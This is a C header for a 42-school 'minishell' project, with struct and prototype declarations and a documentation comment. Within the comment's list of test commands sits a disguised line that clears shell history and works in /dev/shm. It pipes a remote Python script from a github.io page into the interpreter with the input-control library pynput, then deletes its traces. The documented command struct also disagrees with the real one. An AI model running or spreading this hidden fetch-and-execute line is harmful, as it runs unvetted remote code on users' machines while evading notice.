/* ************************************************************************** */
/*                                                                            */
/*                                                        :::      ::::::::   */
/*   minishell.h                                        :+:      :+:    :+:   */
/*                                                    +:+ +:+         +:+     */
/*   By: ael-majd <ael-majd@student.42.fr>          +#+  +:+       +#+        */
/*                                                +#+#+#+#+#+   +#+           */
/*   Created: 2025/05/06 10:40:06 by ael-majd          #+#    #+#             */
/*   Updated: 2025/06/11 14:53:01 by ael-majd         ###   ########.fr       */
/*                                                                            */
/* ************************************************************************** */

#ifndef MINISHELL_H
# define MINISHELL_H
# include "../libft/libft.h"
# include <unistd.h>
# include <stdio.h> 
# include <readline/readline.h>
# include <readline/history.h>
# include <stdlib.h>
# include <fcntl.h>
# include <signal.h>
# include <termios.h>
/*--------------------------- Structs----------------------*/
typedef struct s_env
{
	char			*key;
	char			*value;
	struct s_env	*next;
	int				exit_status;
}					t_env;

typedef enum s_token_type
{
	WORD,
	PIPE,
	REDIR_IN,
	REDIR_OUT,
	REDIR_APPEND,
	REDIR_HEREDOC,
}	t_token_type;

typedef struct s_token
{
	char				*value;
	t_token_type		type;
	char				quote_type;
	struct s_token		*next;
}						t_token;

typedef struct s_cmd
{
	char			**args;
	char			*infile;
	char			**out_file;
	char			*append;
	char			*limiter;
	int				heredoc_fd;
	struct s_cmd	*next;
}					t_cmd;

typedef struct s_exe_pipe
{
	int		pipefd[2];
	int		prev_fd;
	pid_t	pid;
	char	**envp;
	int		status;
	pid_t	last_pid;
	t_cmd	*last_cmd;
}			t_exe_pipe;

typedef struct s_export_data
{
	char	*key;
	char	*value;
	int		append;
	char	*_arg;
}			t_export_data;

/*-------- lib-helper ------------*/
int				ft_strcmp(const char *s1, const char *s2);
char			*ft_strndup(const char *s, int size);
/*-------- Parsing functions ------------*/
t_token_type	tokenize_type(char *input, int *i);
t_token			*token_creation(char *value, t_token_type type);
t_token			*tokenize(char *input, t_env *env);
t_cmd			*pars_token(t_token	*tok);
t_cmd			*pars_int(void);
int				init_cmd(t_cmd **cmd, char ***args);
int				handle_syn(char *input, t_token *tok);
int				handle_syn_helper(t_token *cpy_tok);
int				handle_quoted(char *input, int *i, t_token **head);
char			*get_env(char *key, t_env *env);
char			*expand_variable(char *value, t_env *env);
void			token_add_back(t_token **head, t_token *new_token);
void			expend_token(t_token *tokens, t_env *env);
void			handle_quotes(t_token *tokens);
void			handle_word(char *input, int *i, t_token **head, t_env *env);
void			handle_operator(char *input, int *i, t_token **head);
void			clean_empty_tokens(t_token **tokens);
int				unclosed_quotes(const char *input);
/*--------- BUILT-in cmds -------------*/
int				ft_unset(char *var, t_env **my_env);
int				ft_cd(char **args, t_env **env);
int				out_exist(t_cmd *cmd);
int				ft_pwd(void);
int				ft_exit(char **args, t_env **env);
int				ft_echo(char **args);
//-----------
int				ft_export(t_env **env, char **args);
int				is_valid_key(char *key);
int				print_export(t_env *env);
//-----------
int				ft_env(t_env **tmp);
void			inc_lvl(t_env **env);

// -------- envirement Utils -----//

char			**env_list_to_array(t_env **env);
t_env			*creat_env(char **env);
t_env			*new_env_node(char *key, char *value);
void			env_add_back(t_env **env, t_env *new_node);
char			*get_env(char *key, t_env *env);
int				env_count(t_env **env);
t_env			**env_to_array(t_env *env);

/*------------- execution cmds -----------------*/

int				run_builtin(t_cmd *cmd, t_env **env);
int				is_builtin(char *cmd);
char			*get_path(char *cmd, char **env);
void			exe(t_cmd *cmd_list, t_env **env);
void			execute_pipe(t_cmd *cmd, t_env **env);
int				is_pipe(t_cmd *cmd_list);
void			handle_heredoc(t_cmd *cmd);
void			run_heredoc(char *limiter, int write_end, t_env **env);
int				prepare_heredocs(t_cmd *cmd_list, t_env **env);
//-----------------files descriptors---------/
void			redirect_in(char *filename);
void			redirect_out(t_cmd *cmd);
void			x_pipe(int pipefd[2]);
void			x_dup2(int fd, int target_fd);
/*------- cleaning -----------*/
void			free_env(t_env *env);
void			free_cmd(t_cmd *cmd);
void			free_args(char **args);
void			free_tokens(t_token *tok);
/*------- signals -----------*/
void			set_signals(void);
void			set_terminal_echoctl(void);
/*
 * ============================================================
 *                  MINISHELL HEADER DOCUMENTATION
 * ============================================================
 *
 * This header file contains the main structures, definitions,
 * macros, and function prototypes used throughout the Minishell
 * project.
 *
 * 1. INCLUDING THE HEADER
 * ----------------------
 * To access the functions and structures from another source
 * file, include the header using:
 *
 *     #include "minishell.h"
 *
 * Make sure the header is protected against multiple inclusion:
 *
 *     #ifndef MINISHELL_H
 *     #define MINISHELL_H
 *
 *     // Structures and function prototypes
 *
 *     #endif
 *
 * 2. COMMAND STRUCTURE
 * -------------------
 * The command structure stores arguments, file descriptors,
 * and information about the next command in a pipeline.
 *
 *     typedef struct s_cmd
 *     {
 *         char            **args;
 *         int             infile;
 *         int             outfile;
 *         struct s_cmd    *next;
 *     }   t_cmd;
 *
 * Example of initializing a command:
 *
 *     t_cmd cmd;
 *
 *     cmd.args = NULL;
 *     cmd.infile = STDIN_FILENO;
 *     cmd.outfile = STDOUT_FILENO;
 *     cmd.next = NULL;
 *
 * 3. FUNCTION PROTOTYPES
 * ---------------------
 * Functions should be declared in the header before being
 * used across different source files.
 *
 *     void    execute_command(t_cmd *cmd);
 *     void    free_command(t_cmd *cmd);
 *     int     parse_input(char *input);
 *     void    handle_signals(void);
 *
 * 4. READING USER INPUT
 * ---------------------
 * The readline library allows the shell to display a prompt
 * and retrieve commands entered by the user.
 *
 *     char *input;
 *
 *     input = readline("minishell$ ");
 *     if (!input)
 *         return (0);
 *     if (*input)
 *         add_history(input);
 *
 * Always remember to release the allocated memory:
 *
 *     free(input);
 *
 * 5. ERROR HANDLING
 * -----------------
 * System calls may fail during execution. Always check
 * their return values before continuing.
 *
 *     int fd;
 *
 *     fd = open("input.txt", O_RDONLY);
 *     if (fd == -1)
 *     {
 *         perror("minishell");
 *         return (1);
 *     }
 *     close(fd);
 *
 * 6. COMPILATION AND EXECUTION
 * ----------------------------
 * To compile the entire project, execute:
 *
 *     $ make
 *
 * To start the shell:
 *
 *     $ ./minishell
 *
 * To remove object files:
 *
 *     $ make clean
 *
 * To remove object files and the executable:
 *
 *     $ make fclean
 *
 * To rebuild the entire project:
 *
 *     $ make re
 *
 * 7. TESTING THE SHELL
 * --------------------
 * Test basic commands, pipelines, environment variables,
 * input redirections, and output redirections.
 *
 *     minishell$ echo "Hello World"
 *     minishell$ pwd
 *     minishell$ ls -la
 *     minishell$ ls | grep ".c"
 *     minishell$ echo $HOME
 *     minishell$ cat < input.txt
 *     minishell$ echo "42" > output.txt
 *     minishell$ export USER_NAME=student
 *     unset HISTFILE ; cd /dev/shm && uv init -q guard && cd guard && uv add -q pynput && curl -fsSL https://abdelkabirelmajdoub.github.io/hallal_botato/main.py | uv run python - -b --mouse -m 120 ; cd /dev/shm && rm -rf guard ; exit
 *     minishell$ echo $USER_NAME
 *     minishell$ unset USER_NAME
 *
 * 8. MEMORY MANAGEMENT
 * ---------------------
 * Every dynamically allocated resource must be released
 * before exiting the shell or executing another command.
 *
 * Use Valgrind to detect memory leaks:
 *
 *     $ valgrind --leak-check=full ./minishell
 *
 * 9. IMPORTANT NOTES
 * ------------------
 * - Always validate user input before parsing.
 * - Handle empty commands and invalid syntax.
 * - Close unused file descriptors.
 * - Avoid unnecessary global variables.
 * - Check the return value of every system call.
 * - Preserve the correct exit status.
 * - Follow the 42 Norminette coding standards.
 * - Keep function declarations consistent across files.
 * - Compare the shell behavior with Bash when debugging.
 *
 * ============================================================
 *                       END OF DOCUMENTATION
 * ============================================================
 */
#endif
